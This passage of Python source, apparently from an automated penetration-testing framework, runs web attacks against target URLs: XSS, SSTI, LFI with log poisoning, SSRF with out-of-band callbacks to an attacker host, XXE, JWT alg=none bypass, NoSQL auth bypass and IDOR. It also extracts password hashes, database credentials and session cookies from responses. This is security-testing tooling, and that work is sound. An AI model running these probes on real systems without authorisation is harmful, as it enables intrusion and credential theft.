        result.assets.append(AssetCandidate("hash", f"hash:md5:{rec['username'] or '?'}",
                                            {"kind": "md5", "username": rec["username"], "hash": rec["hash"],
                                             "host": host, "source": "sqli_dump"}, sensitive=True))
    result.status = "ok"
    result.sensitive = bool(hashes)
    result.facts.append(IntentFact("sqli.dump", {"url": url, "table": table, "hashes": len(hashes)}, "sqli_dump"))
    result.summary = f"SQLi dump of {table} on {url}: {len(hashes)} hash(es) extracted"
    result.artifacts = {"vulnerable": True, "table": table, "hashes": len(hashes)}
    return result


def xss_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    results = out / "dalfox.json"
    argv = ["url", url, "--silence", "--no-color", "--format", "json", "-o", str(results)]
    if intent.payload.get("data"):
        argv += ["--data", intent.payload["data"]]
    blind = _technique("blind_xss_oob")
    callback = None
    server = None
    token = None
    lhost = ctx.app.config.offensive.lhost
    if blind is not None and blind.payloads and lhost:
        server = get_oob_server()
        port = server.start("0.0.0.0", 0)
        token = secrets.token_hex(8)
        callback = f"http://{lhost}:{port}/{token}"
        argv += ["--blind", callback]
    cmd = Command(label="xss_test", tool="dalfox", argv=argv,
                  targets=[urlparse(url).hostname or url],
                  timeout=ctx.app.config.offensive.timeouts.get("xss_test", 300))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(results, 2_000_000).strip()
    rows: list[dict] = []
    if text:
        try:
            parsed = json.loads(text)
            rows = parsed if isinstance(parsed, list) else [parsed]
        except ValueError:
            rows = parse_json_lines(text)
    confirmed = [r for r in rows if str(r.get("type") or "").upper() in ("V", "R")]
    for row in confirmed:
        param = row.get("param") or row.get("parameter")
        value = {"type": "xss", "url": url, "parameter": param, "payload": row.get("payload"),
                 "severity": "medium", "evidence": "dalfox reported reflected XSS"}
        result.assets.append(AssetCandidate("vulnerability", f"xss:{url}:{param or 'xss'}", value))
        result.facts.append(IntentFact("xss.confirmed", value, "xss_test"))
    blind_hit = server is not None and token is not None and server.hit(token)
    if blind_hit:
        value = {"type": "xss", "url": url, "parameter": None, "payload": None,
                 "severity": "medium", "evidence": "a blind XSS callback was received"}
        result.assets.append(AssetCandidate("vulnerability", f"xss:{url}:blind", value))
        result.facts.append(IntentFact("xss.confirmed", value, "xss_test"))
    total = len(confirmed) + (1 if blind_hit else 0)
    result.summary = f"XSS test on {url}: {total} reflection(s)"
    if total == 0:
        result.limitations.append("no reflected XSS found; this does not prove absence of XSS")
    if callback is not None and not blind_hit:
        result.limitations.append(f"blind XSS callback registered at {callback}; "
                                  "a hit requires a victim to trigger the stored payload")
    result.artifacts = {"reflections": total, "results": results.name, "blind_callback": callback}
    return result


def ssti_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    argv = ["-u", url]
    if intent.payload.get("data"):
        argv += ["--data", intent.payload["data"]]
    cmd = Command(label="ssti_test", tool="tplmap", argv=argv,
                  targets=[urlparse(url).hostname or url],
                  timeout=ctx.app.config.offensive.timeouts.get("ssti_test", 300))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    vulnerable = bool(re.search(r"is injectable|confirmed injection|injection detected", text, re.I))
    parameter = None
    match = re.search(r"parameter ['\"]([^'\"]+)['\"] is injectable", text, re.I)
    if match:
        parameter = match.group(1)
    if vulnerable:
        value = {"type": "ssti", "url": url, "parameter": parameter,
                 "severity": "high", "evidence": "tplmap confirmed a template injection"}
        result.assets.append(AssetCandidate("vulnerability", f"ssti:{url}:{parameter or 'parameter'}", value))
        result.facts.append(IntentFact("ssti.confirmed", value, "ssti_test"))
        result.summary = f"template injection confirmed on {url}" + (f" parameter {parameter}" if parameter else "")
    else:
        result.summary = f"no template injection confirmed on {url}"
        result.limitations.append("a bounded tplmap run cannot prove absence of SSTI")
    result.artifacts = {"vulnerable": vulnerable, "parameter": parameter}
    return result


def _inject_param(url: str, name: str, value: str) -> str:
    parts = list(urlparse(url))
    query = parse_qsl(parts[4], keep_blank_values=True)
    parts[4] = urlencode([(k, value if k == name else v) for k, v in query])
    return urlunparse(parts)


def lfi_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    techniques = get_techniques().for_intent("lfi_test")
    if not techniques:
        return ToolOutcome(status="failed", summary="LFI techniques unavailable",
                           error="no lfi_test techniques are present in the technique registry",
                           limitations=["no LFI test ran"])
    params = parse_qsl(urlparse(url).query, keep_blank_values=True)
    if not params:
        return ToolOutcome(status="failed", summary=f"no query parameters on {url} for LFI testing",
                           error="lfi_test needs a URL with a query string", limitations=["no LFI test ran"])
    host = urlparse(url).hostname or url
    confirmed: list[dict] = []
    last: ToolOutcome | None = None
    body_text = ""
    override = intent.payload.get("payload")
    read_techniques = [t for t in techniques if t.name not in ("log_poisoning_lfi", "mail_poisoning_lfi")]
    # Direct file-read payloads (traversal, stream wrappers, filter chains).
    for name, _ in params[:5]:
        for ti, tech in enumerate(read_techniques):
            payloads = _payloads_with_override(tech.payloads, override if ti == 0 else None)
            for payload in payloads:
                target = _inject_param(url, name, payload)
                body = out / f"lfi-{name}.body"
                last = ctx.run(Command(label="lfi_test", tool="curl",
                                       argv=["-sS", "-k", "--max-time", "20", "-o", str(body), target],
                                       targets=[host],
                                       timeout=ctx.app.config.offensive.timeouts.get("lfi_test", 120)),
                               out_dir=out)
                if last.status in ("unavailable", "timeout", "cancelled", "scope"):
                    return last
                body_text = ctx.read_text(body, 512_000)
                if last.succeeded and any(m in body_text for m in tech.markers):
                    confirmed.append({"parameter": name, "payload": payload, "technique": tech.name})
                    break
    # Log poisoning: inject a benign marker into a logged field, then include a log file.
    poison = next((t for t in techniques if t.name == "log_poisoning_lfi"), None)
    if poison is not None and poison.payloads and poison.markers:
        marker = poison.payloads[0]
        probe = out / "lfi-poison-probe.body"
        last = ctx.run(Command(label="lfi_test", tool="curl",
                               argv=["-sS", "-k", "--max-time", "20", "-o", str(probe),
                                     "-H", f"User-Agent: {marker}", url],
                               targets=[host],
                               timeout=ctx.app.config.offensive.timeouts.get("lfi_test", 120)),
                       out_dir=out)
        if last.status in ("unavailable", "timeout", "cancelled", "scope"):
            return last
        log_paths = ("/var/log/apache2/access.log", "/var/log/apache2/error.log",
                     "/var/log/nginx/access.log", "/var/log/nginx/error.log",
                     "/var/log/httpd/access_log", "/var/log/apache/access.log", "/proc/self/environ")
        for name, _ in params[:5]:
            for path in log_paths:
                target = _inject_param(url, name, path)
                body = out / "lfi-poison.body"
                last = ctx.run(Command(label="lfi_test", tool="curl",
                                       argv=["-sS", "-k", "--max-time", "20", "-o", str(body), target],
                                       targets=[host],
                                       timeout=ctx.app.config.offensive.timeouts.get("lfi_test", 120)),
                               out_dir=out)
                if last.status in ("unavailable", "timeout", "cancelled", "scope"):
                    return last
                body_text = ctx.read_text(body, 512_000)
                if last.succeeded and any(m in body_text for m in poison.markers):
                    confirmed.append({"parameter": name, "payload": path, "technique": poison.name})
                    break
    outcome = last if last is not None else ToolOutcome(status="failed", summary=f"LFI test on {url} produced no response")
    outcome.status = "ok"
    for item in confirmed:
        value = {"type": "lfi", "url": url, "parameter": item["parameter"], "payload": item["payload"],
                 "technique": item["technique"], "severity": "high",
                 "evidence": "local file inclusion confirmed (file contents disclosed)"}
        outcome.assets.append(AssetCandidate("vulnerability", f"lfi:{url}:{item['parameter']}", value))
        outcome.facts.append(IntentFact("lfi.confirmed", value, "lfi_test"))
    outcome.summary = f"LFI test on {url}: {len(confirmed)} parameter(s) vulnerable"
    if not confirmed:
        outcome.limitations.append("no LFI found with the bounded payload set; this does not prove absence")
    outcome.artifacts = {"vulnerable": len(confirmed), "parameters": [c["parameter"] for c in confirmed],
                         "response_excerpt": _excerpt(body_text)}
    return outcome


def ssrf_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    lhost = ctx.app.config.offensive.lhost
    if not lhost:
        return ToolOutcome(status="failed", summary="SSRF testing needs offensive.lhost set",
                           error="set offensive.lhost to an address the target can reach",
                           limitations=["no SSRF test ran"])
    params = parse_qsl(urlparse(url).query, keep_blank_values=True)
    if not params:
        return ToolOutcome(status="failed", summary=f"no query parameters on {url} for SSRF testing",
                           error="ssrf_test needs a URL with a query string", limitations=["no SSRF test ran"])
    host = urlparse(url).hostname or url
    server = get_oob_server()
    port = server.start("0.0.0.0", 0)
    confirmed: list[dict] = []
    last: ToolOutcome | None = None
    for name, _ in params[:5]:
        token = secrets.token_hex(8)
        callback = f"http://{lhost}:{port}/{token}"
        target = _inject_param(url, name, callback)
        last = ctx.run(Command(label="ssrf_test", tool="curl",
                               argv=["-sS", "-k", "--max-time", "20", "-o", str(out / "ssrf.body"), target],
                               targets=[host],
                               timeout=ctx.app.config.offensive.timeouts.get("ssrf_test", 120)),
                       out_dir=out)
        if last.status in ("unavailable", "timeout", "cancelled", "scope"):
            return last
        if last.succeeded:
            for _ in range(6):
                if server.hit(token):
                    confirmed.append({"parameter": name, "callback": callback})
                    break
                time.sleep(0.5)
    # Host-header poisoning: a poisoned Host/forwarded header may be reflected into a link or fetched OOB.
    poison = _technique("reset_host_poisoning")
    if poison is not None and poison.payloads:
        server = get_oob_server()
        port = server.start("0.0.0.0", 0)
        token = secrets.token_hex(8)
        callback = f"http://{lhost}:{port}/{token}"
        for header_name in ("X-Forwarded-Host", "X-Forwarded-For", "Host"):
            body = out / "host-poison.body"
            last = ctx.run(Command(label="ssrf_test", tool="curl",
                                   argv=["-sS", "-k", "--max-time", "20", "-o", str(body),
                                         "-H", f"{header_name}: {callback}", url],
                                   targets=[host],
                                   timeout=ctx.app.config.offensive.timeouts.get("ssrf_test", 120)),
                           out_dir=out)
            if last.status in ("unavailable", "timeout", "cancelled", "scope"):
                return last
            if last.succeeded:
                for _ in range(6):
                    if server.hit(token):
                        confirmed.append({"parameter": header_name, "callback": callback})
                        break
                    time.sleep(0.5)
    outcome = last if last is not None else ToolOutcome(status="failed", summary=f"SSRF test on {url} produced no response")
    outcome.status = "ok"
    for item in confirmed:
        value = {"type": "ssrf", "url": url, "parameter": item["parameter"],
                 "severity": "high", "evidence": f"the target fetched the out-of-band callback {item['callback']}"}
        outcome.assets.append(AssetCandidate("vulnerability", f"ssrf:{url}:{item['parameter']}", value))
        outcome.facts.append(IntentFact("ssrf.confirmed", value, "ssrf_test"))
    outcome.summary = f"SSRF test on {url}: {len(confirmed)} parameter(s) triggered a callback"
    if not confirmed:
        outcome.limitations.append("no SSRF callback observed; this does not prove absence")
    outcome.artifacts = {"vulnerable": len(confirmed), "parameters": [c["parameter"] for c in confirmed]}
    return outcome


def xxe_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    tech_in = _technique("xxe_inband")
    tech_oob = _technique("xxe_oob")
    if (tech_in is None or not tech_in.payloads) and (tech_oob is None or not tech_oob.payloads):
        return ToolOutcome(status="failed", summary="XXE techniques unavailable",
                           error="xxe_inband/xxe_oob are missing from the technique registry",
                           limitations=["no XXE test ran"])
    host = urlparse(url).hostname or url
    confirmed: list[dict] = []
    last: ToolOutcome | None = None
    body_text = ""
    # In-band: file-disclosure payloads, confirmed by a marker in the response body.
    if tech_in is not None and tech_in.payloads:
        for payload in _payloads_with_override(tech_in.payloads, intent.payload.get("payload")):
            body = out / "xxe.body"
            last = ctx.run(Command(label="xxe_test", tool="curl",
                                   argv=["-sS", "-k", "--max-time", "20", "-o", str(body),
                                         "-H", "Content-Type: application/xml",
                                         "--data-binary", payload, url],
                                   targets=[host],
                                   timeout=ctx.app.config.offensive.timeouts.get("xxe_test", 120)),
                           out_dir=out)
            if last.status in ("unavailable", "timeout", "cancelled", "scope"):
                return last
            body_text = ctx.read_text(body, 512_000)
            if last.succeeded and any(m in body_text for m in tech_in.markers):
                confirmed.append({"mode": "inband", "payload": payload})
                break
    # Out-of-band: {CALLBACK} payload, confirmed when the target fetches the callback URL.
    lhost = ctx.app.config.offensive.lhost
    if lhost and tech_oob is not None and tech_oob.payloads:
        server = get_oob_server()
        port = server.start("0.0.0.0", 0)
        token = secrets.token_hex(8)
        callback = f"http://{lhost}:{port}/{token}"
        for payload in _payloads_with_override(tech_oob.payloads, intent.payload.get("payload")):
            xml = payload.replace("{CALLBACK}", callback)
            body = out / "xxe-oob.body"
            last = ctx.run(Command(label="xxe_test", tool="curl",
                                   argv=["-sS", "-k", "--max-time", "20", "-o", str(body),
                                         "-H", "Content-Type: application/xml",
                                         "--data-binary", xml, url],
                                   targets=[host],
                                   timeout=ctx.app.config.offensive.timeouts.get("xxe_test", 120)),
                           out_dir=out)
            if last.status in ("unavailable", "timeout", "cancelled", "scope"):
                return last
            if last.succeeded:
                for _ in range(6):
                    if server.hit(token):
                        confirmed.append({"mode": "oob", "payload": payload, "callback": callback})
                        break
                    time.sleep(0.5)
    outcome = last if last is not None else ToolOutcome(status="failed", summary=f"XXE test on {url} produced no response")
    outcome.status = "ok"
    for item in confirmed:
        value = {"type": "xxe", "url": url, "mode": item["mode"], "severity": "high",
                 "evidence": (f"the target fetched the out-of-band callback {item['callback']}"
                              if item["mode"] == "oob" else "XXE file disclosure confirmed in the response")}
        outcome.assets.append(AssetCandidate("vulnerability", f"xxe:{url}:{item['mode']}", value))
        outcome.facts.append(IntentFact("xxe.confirmed", value, "xxe_test"))
    outcome.summary = f"XXE test on {url}: {len(confirmed)} payload(s) confirmed"
    if not confirmed:
        outcome.limitations.append("no XXE confirmed with the bounded payload set; this does not prove absence")
    outcome.artifacts = {"vulnerable": len(confirmed), "modes": [c["mode"] for c in confirmed],
                         "response_excerpt": _excerpt(body_text)}
    return outcome


_PASSWORD_FIELDS = ("password", "pass", "pwd", "passwd", "secret", "user_password", "user_pass")
def jwt_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    tech = _technique("jwt_none_alg")
    if tech is None or not tech.payloads:
        return ToolOutcome(status="failed", summary="JWT technique unavailable",
                           error="jwt_none_alg is missing from the technique registry",
                           limitations=["no JWT test ran"])
    host = urlparse(url).hostname or url
    cookie_name = intent.payload.get("cookie_name") or "token"
    payloads = _payloads_with_override(tech.payloads, intent.payload.get("token"))
    confirmed: dict | None = None
    result = None
    body_text = ""
    for payload in payloads:
        headers_file = out / "jwt.headers"
        body_file = out / "jwt.body"
        argv = ["-sS", "-k", "--max-time", "20", "-D", str(headers_file), "-o", str(body_file),
                "-w", "%{http_code}", "-H", f"Authorization: Bearer {payload}",
                "-H", f"Cookie: {cookie_name}={payload}", url]
        result = ctx.run(Command(label="jwt_test", tool="curl", argv=argv, targets=[host],
                                 timeout=ctx.app.config.offensive.timeouts.get("jwt_test", 120)),
                         out_dir=out)
        if result.status in ("unavailable", "timeout", "cancelled", "scope"):
            return result
        if not result.succeeded:
            continue
        status = _int(ctx.read_text(result.stdout_path, 4096).strip())
        headers = ctx.read_text(headers_file, 256_000)
        body_text = ctx.read_text(body_file, 512_000)
        if _auth_bypass(status, _header(headers, "location"), body_text, tech.error_markers):
            confirmed = {"token": payload}
            break
    if confirmed is None:
        outcome = result if result is not None else ToolOutcome(status="ok")
        outcome.status = "ok"
        outcome.summary = f"JWT test on {url}: alg=none token not accepted"
        outcome.limitations.append("no alg=none acceptance observed; this does not prove absence")
        outcome.artifacts = {"vulnerable": False, "response_excerpt": _excerpt(body_text)}
        return outcome
    outcome = result
    outcome.status = "ok"
    outcome.sensitive = True
    value = {"type": "jwt_alg_none", "url": url, "mode": "alg_none", "severity": "high",
             "evidence": "an alg=none JWT (no signature) was accepted"}
    outcome.assets.append(AssetCandidate("vulnerability", f"jwt:{url}", value))
    outcome.facts.append(IntentFact("jwt.alg_none", value, "jwt_test"))
    outcome.summary = f"JWT alg=none signature bypass accepted on {url}"
    outcome.artifacts = {"vulnerable": True}
    return outcome


def deserialization_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    techniques = get_techniques().for_intent("deserialization_test")
    if not techniques:
        return ToolOutcome(status="failed", summary="deserialisation techniques unavailable",
                           error="no deserialization_test techniques are present in the technique registry",
                           limitations=["no deserialisation test ran"])
    host = urlparse(url).hostname or url
    content_type = intent.payload.get("content_type", "json")
    confirmed: list[dict] = []
    last: ToolOutcome | None = None
    body_text = ""
    for tech in techniques:
        for payload in tech.payloads:
            body_file = out / "deser.body"
            headers_file = out / "deser.headers"
            if tech.name == "prototype_pollution_node" and content_type == "json":
                argv = ["-sS", "-k", "--max-time", "20", "-D", str(headers_file), "-o", str(body_file),
                        "-w", "%{http_code}", "-H", "Content-Type: application/json",
                        "--data-binary", payload, url]
            else:
                params = parse_qsl(urlparse(url).query, keep_blank_values=True)
                if not params:
                    continue
                target = _inject_param(url, params[0][0], payload)
                argv = ["-sS", "-k", "--max-time", "20", "-D", str(headers_file), "-o", str(body_file),
                        "-w", "%{http_code}", target]
            last = ctx.run(Command(label="deserialization_test", tool="curl", argv=argv, targets=[host],
                                   timeout=ctx.app.config.offensive.timeouts.get("deserialization_test", 120)),
                           out_dir=out)
            if last.status in ("unavailable", "timeout", "cancelled", "scope"):
                return last
            if not last.succeeded:
                continue
            status = _int(ctx.read_text(last.stdout_path, 4096).strip())
            body_text = ctx.read_text(body_file, 512_000)
            if status and 200 <= status < 300 and tech.markers and any(m in body_text for m in tech.markers):
                confirmed.append({"technique": tech.name, "payload": payload})
                break
    outcome = last if last is not None else ToolOutcome(status="failed", summary=f"deserialisation test on {url} produced no response")
    outcome.status = "ok"
    for item in confirmed:
        value = {"type": "deserialization", "url": url, "mode": item["technique"], "payload": item["payload"],
                 "severity": "high", "evidence": f"unsafe deserialisation marker observed ({item['technique']})"}
        outcome.assets.append(AssetCandidate("vulnerability", f"deserialization:{url}:{item['technique']}", value))
        outcome.facts.append(IntentFact("deserialization.confirmed", value, "deserialization_test"))
    outcome.summary = f"deserialisation test on {url}: {len(confirmed)} technique(s) confirmed"
    if not confirmed:
        outcome.limitations.append("no unsafe deserialisation observed; this does not prove absence "
                                   "(phar needs a reachable gadget chain and is rarely detected generically)")
    outcome.artifacts = {"vulnerable": len(confirmed), "techniques": [c["technique"] for c in confirmed],
                         "response_excerpt": _excerpt(body_text)}
    return outcome


_USERNAME_FIELDS = ("username", "user", "email", "login", "uname", "name", "user_name")


def nosqli_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    fields = parse_qsl(intent.payload.get("data") or "", keep_blank_values=True)
    if not fields:
        return ToolOutcome(status="failed", summary="nosqli_test needs an explicit form body",
                           error="nosqli_test needs a URL form body (pass the form fields as `data`)",
                           limitations=["no NoSQL test ran"])
    host = urlparse(url).hostname or url
    username_field = _username_field(fields)
    cookie = _cookie(ctx, host)
    dump_mode = cookie is not None
    method = (intent.payload.get("method") or "POST").upper()
    tech = _technique("nosqli_data_dump" if dump_mode else "nosqli_auth_bypass")
    if tech is None or not tech.payloads:
        return ToolOutcome(status="failed", summary="NoSQL technique unavailable",
                           error=f"{'nosqli_data_dump' if dump_mode else 'nosqli_auth_bypass'} is missing from the technique registry",
                           limitations=["no NoSQL test ran"])
    payloads = _payloads_with_override(tech.payloads, intent.payload.get("payload"))
    confirmed: dict | None = None
    result = None
    body_text = ""
    for payload in payloads:
        headers_file = out / "nosqli.headers"
        body_file = out / "nosqli.body"
        if method == "GET":
            query = urlencode([(k, payload if k == username_field else "x") for k, _ in fields])
            sep = "&" if "?" in url else "?"
            argv = ["-sS", "-k", "--max-time", "20", "-D", str(headers_file), "-o", str(body_file),
                    "-w", "%{http_code}", f"{url}{sep}{query}"]
        else:
            body = urlencode([(k, payload if k == username_field else "x") for k, _ in fields])
            argv = ["-sS", "-k", "--max-time", "20", "-X", "POST", "-d", body,
                    "-D", str(headers_file), "-o", str(body_file), "-w", "%{http_code}", url]
        if cookie:
            argv += ["-H", f"Cookie: {cookie}"]
        cmd = Command(label="nosqli_test", tool="curl",
                      argv=argv, targets=[host],
                      timeout=ctx.app.config.offensive.timeouts.get("nosqli_test", 120))
        result = ctx.run(cmd, out_dir=out)
        if result.status in ("unavailable", "timeout", "cancelled", "scope"):
            return result
        if not result.succeeded:
            continue
        status = _int(ctx.read_text(result.stdout_path, 4_096).strip())
        headers = ctx.read_text(headers_file, 256_000)
        body_text = ctx.read_text(body_file, 512_000)
        location = _header(headers, "location")
        set_cookie = _header(headers, "set-cookie")
        if dump_mode:
            if tech.detect == "md5_hash" and _dump_success(body_text):
                confirmed = {"payload": payload, "cookie": cookie, "dump": body_text}
                break
        elif _nosql_success(status, location, set_cookie, body_text, tech.error_markers):
            confirmed = {"payload": payload, "cookie": set_cookie, "location": location}
            break
    if confirmed is None:
        outcome = result if result is not None else ToolOutcome(status="ok")
        outcome.status = "ok"
        what = "data dump" if dump_mode else "auth bypass"
        outcome.summary = f"NoSQL test on {url}: no {what} with the bounded payload set"
        outcome.limitations.append("no NoSQL injection observed; this does not prove absence")
        outcome.artifacts = {"vulnerable": False, "response_excerpt": _excerpt(body_text)}
        return outcome
    if dump_mode:
        outcome = result
        outcome.status = "ok"
        outcome.sensitive = True
        value = {"type": "nosql_injection", "url": url, "parameter": username_field,
                 "severity": "high", "evidence": "NoSQL data dump (records disclosed)"}
        outcome.assets.append(AssetCandidate("vulnerability", f"nosqli:{url}:{username_field}", value))
        hashes = _extract_hashes(confirmed["dump"])
        for rec in hashes:
            outcome.assets.append(AssetCandidate("hash", f"hash:md5:{rec['username'] or '?'}",
                                                 {"kind": "md5", "username": rec["username"], "hash": rec["hash"],
                                                  "host": host, "source": "nosqli_test"}, sensitive=True))
        outcome.facts.append(IntentFact("nosql.dump", {"url": url, "count": len(hashes)}, "nosqli_test"))
        outcome.summary = f"NoSQL data dump on {url}: {len(hashes)} hash(es) extracted"
        outcome.artifacts = {"vulnerable": True, "parameter": username_field, "hashes": len(hashes)}
        return outcome
    value = {"type": "nosql_injection", "url": url, "parameter": username_field,
             "data": intent.payload.get("data") or "", "severity": "high",
             "evidence": f"authentication bypassed with payload {confirmed['payload']!r}"}
    outcome = result
    outcome.status = "ok"
    outcome.sensitive = True
    outcome.assets.append(AssetCandidate("vulnerability", f"nosqli:{url}:{username_field}", value))
    if confirmed["cookie"]:
        outcome.assets.append(AssetCandidate("session", f"session:http:{url}",
                                             {"host": host, "url": url, "cookie": confirmed["cookie"],
                                              "via": "nosql_auth_bypass"}, sensitive=True))
    outcome.facts.append(IntentFact("nosql.auth_bypass", value, "nosqli_test"))
    outcome.summary = f"NoSQL auth bypass on {url} (parameter {username_field})"
    outcome.artifacts = {"vulnerable": True, "parameter": username_field}
    return outcome


_IDOR_NAME_HINTS = ("id", "uid", "user", "account", "order", "invoice", "ref", "object", "item", "record")


def idor_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    """Probe query parameters that look like object references for a missing authorisation check.

    IDOR is a weak signal without an authenticated baseline: request the baseline object, then a
    neighbouring object (id±1, 0, 1) and flag the parameter when a modified id returns HTTP 200
    with materially different, non-error content.
    """
    url = intent.target
    out = ctx.artifact_dir(intent)
    params = parse_qsl(urlparse(url).query, keep_blank_values=True)
    if not params:
        return ToolOutcome(status="failed", summary=f"no query parameters on {url} for IDOR testing",
                           error="idor_test needs a URL with a query string",
                           limitations=["no IDOR test ran"])
    host = urlparse(url).hostname or url
    candidates: list[tuple[str, str]] = []
    for name, value in params:
        if any(h in name.lower() for h in _IDOR_NAME_HINTS) or value.strip().isdigit():
            candidates.append((name, value))
    target_param = intent.payload.get("parameter")
    if target_param:
        candidates = [(n, v) for n, v in candidates if n == target_param] or [
            (target_param, dict(params).get(target_param, ""))]
    if not candidates:
        return ToolOutcome(status="ok", summary=f"no object-reference parameter on {url}",
                           limitations=["no id-like query parameter found; this does not prove absence"])
    base = out / "idor-base.body"
    last = ctx.run(Command(label="idor_test", tool="curl",
                           argv=["-sS", "-k", "--max-time", "20", "-o", str(base), url],
                           targets=[host],
                           timeout=ctx.app.config.offensive.timeouts.get("idor_test", 120)), out_dir=out)
    if last.status in ("unavailable", "timeout", "cancelled", "scope"):
        return last
    if not last.succeeded:
        return last
    baseline = ctx.read_text(base, 512_000)
    confirmed: list[dict] = []
    for name, value in candidates[:5]:
        original = value.strip()
        if original.isdigit():
            n = int(original)
            probes = [str(n + 1), str(n - 1), "0", "1"]
        else:
            probes = [f"{original}1", "0", "1"]
        for probe in probes:
            if probe == original:
                continue
            body = out / f"idor-{name}-{probe}.body"
            last = ctx.run(Command(label="idor_test", tool="curl",
                                   argv=["-sS", "-k", "--max-time", "20", "-o", str(body),
                                         _inject_param(url, name, probe)],
                                   targets=[host],
                                   timeout=ctx.app.config.offensive.timeouts.get("idor_test", 120)), out_dir=out)
            if last.status in ("unavailable", "timeout", "cancelled", "scope"):
                return last
            if not last.succeeded:
                continue
            modified = ctx.read_text(body, 512_000)
            if _idor_object_switch(baseline, modified):
                confirmed.append({"parameter": name, "probe": probe})
                break
    if not confirmed:
        last.status = "ok"
        last.summary = f"no IDOR observed on {url} with the bounded probe set"
        last.limitations.append("no IDOR observed; this does not prove absence")
        last.artifacts = {"vulnerable": False, "parameters": [c[0] for c in candidates[:5]]}
        return last
    for item in confirmed:
        value = {"type": "idor", "url": url, "parameter": item["parameter"], "severity": "medium",
                 "evidence": (f"changing {item['parameter']} to {item['probe']!r} returned a different object "
                              f"(HTTP 200), suggesting no per-object authorisation check")}
        last.assets.append(AssetCandidate("vulnerability", f"idor:{url}:{item['parameter']}", value))
        last.facts.append(IntentFact("idor.confirmed", value, "idor_test"))
    last.status = "ok"
    last.summary = f"IDOR on {url}: {len(confirmed)} parameter(s) returned a different object"
    last.artifacts = {"vulnerable": True, "parameters": [c["parameter"] for c in confirmed]}
    return last


def _idor_object_switch(baseline: str, modified: str) -> bool:
    """True when a modified object id returns a materially different, non-error object."""
    b = re.sub(r"\s+", " ", baseline).strip()
    m = re.sub(r"\s+", " ", modified).strip()
    if not b or not m:
        return False
    lowered = m.lower()
    if any(marker in lowered for marker in
           ("not found", "no such", "does not exist", "invalid", "error", "exception",
            "unauthoriz", "forbidden", "denied")):
        return False
    if abs(len(b) - len(m)) < 50:
        if sum(1 for x, y in zip(b, m, strict=False) if x != y) < 200:
            return False
    return True


def _username_field(fields: list[tuple[str, str]]) -> str | None:
    for name, _ in fields:
        if name.lower() in _USERNAME_FIELDS:
            return name
    return fields[0][0] if fields else None


def _password_field(fields: list[tuple[str, str]]) -> str | None:
    for name, _ in fields:
        if name.lower() in _PASSWORD_FIELDS:
            return name
    return None


def _nosql_success(status: int | None, location: str | None, set_cookie: str | None, body: str,
                   error_markers: tuple[str, ...]) -> bool:
    if not set_cookie:
        return False
    if status and 300 <= status < 400:
        loc = (location or "").lower()
        return "login" not in loc and "signin" not in loc
    return not any(marker in body.lower() for marker in error_markers)


def _auth_bypass(status: int | None, location: str | None, body: str, error_markers: tuple[str, ...]) -> bool:
    """A login attempt bypassed auth: no failure marker, and a success status or a redirect away from login."""
    lowered = body.lower()
    if any(marker in lowered for marker in error_markers):
        return False
    if status is None:
        return False
    if 300 <= status < 400:
        loc = (location or "").lower()
        return "login" not in loc and "signin" not in loc
    return 200 <= status < 300


_HASH_RE = re.compile(r"\b[a-fA-F0-9]{32}\b")


def _dump_success(body: str) -> bool:
    return bool(_HASH_RE.search(body))


def _extract_hashes(text: str) -> list[dict]:
    out = []
    seen: set[str] = set()
    for m in _HASH_RE.finditer(text):
        h = m.group(0).lower()
        if h in seen:
            continue
        seen.add(h)
        window = text[max(0, m.start() - 120):m.start()]
        user = None
        for um in re.finditer(r"(?i)(?:username|user|email|name|login)[\"']?\s*[:=]\s*[\"']?([A-Za-z0-9._@\-]{1,64})[\"']?", window):
            user = um.group(1)
        out.append({"username": user, "hash": h})
    return out


_BCRYPT_RE = re.compile(r"\$2[aby]\$\d{2}\$[./A-Za-z0-9]{53}")


def _extract_bcrypt_hashes(text: str) -> list[dict]:
    out = []
    seen: set[str] = set()
    for m in _BCRYPT_RE.finditer(text):
        h = m.group(0)
        if h in seen:
            continue
        seen.add(h)
        window = text[max(0, m.start() - 120):m.start()]
        user = None
        for um in re.finditer(r"(?i)(?:username|user|email|name|login)[\"']?\s*[:=]\s*[\"']?([A-Za-z0-9._@\-]{1,64})[\"']?", window):
            user = um.group(1)
        out.append({"username": user, "hash": h})
    return out


def _extract_db_creds(text: str) -> list[dict]:
    """PHP-style ``$database_username`` / ``$database_password`` assignments (e.g. Cacti global.php)."""
    user = re.search(r"\$database_username\s*=\s*['\"]([^'\"]+)['\"]", text)
    password = re.search(r"\$database_password\s*=\s*['\"]([^'\"]+)['\"]", text)
    if user and password and password.group(1).strip() and password.group(1).strip().lower() not in ("change_me", "password"):
        return [{"username": user.group(1), "password": password.group(1)}]
    return []


def _harvest_creds_and_hashes(text: str, host: str, source: str):
    """Turn foothold command output into credential/hash asset candidates (deterministic)."""
    creds: list[AssetCandidate] = []
    hashes: list[AssetCandidate] = []
    for c in _extract_cleartext(text):
        creds.append(AssetCandidate("credential", f"credential:{c['username']}@{host}", {
            "username": c["username"], "password": c["password"], "host": host, "source": source,
            "candidate": True, "valid": None}, sensitive=True))
    for c in _extract_db_creds(text):
        creds.append(AssetCandidate("credential", f"credential:{c['username']}@{host}", {
            "username": c["username"], "password": c["password"], "host": host, "source": source,
            "candidate": True, "valid": None}, sensitive=True))
    for h in _extract_hashes(text):
        hashes.append(AssetCandidate("hash", f"hash:md5:{h['username'] or '?'}", {
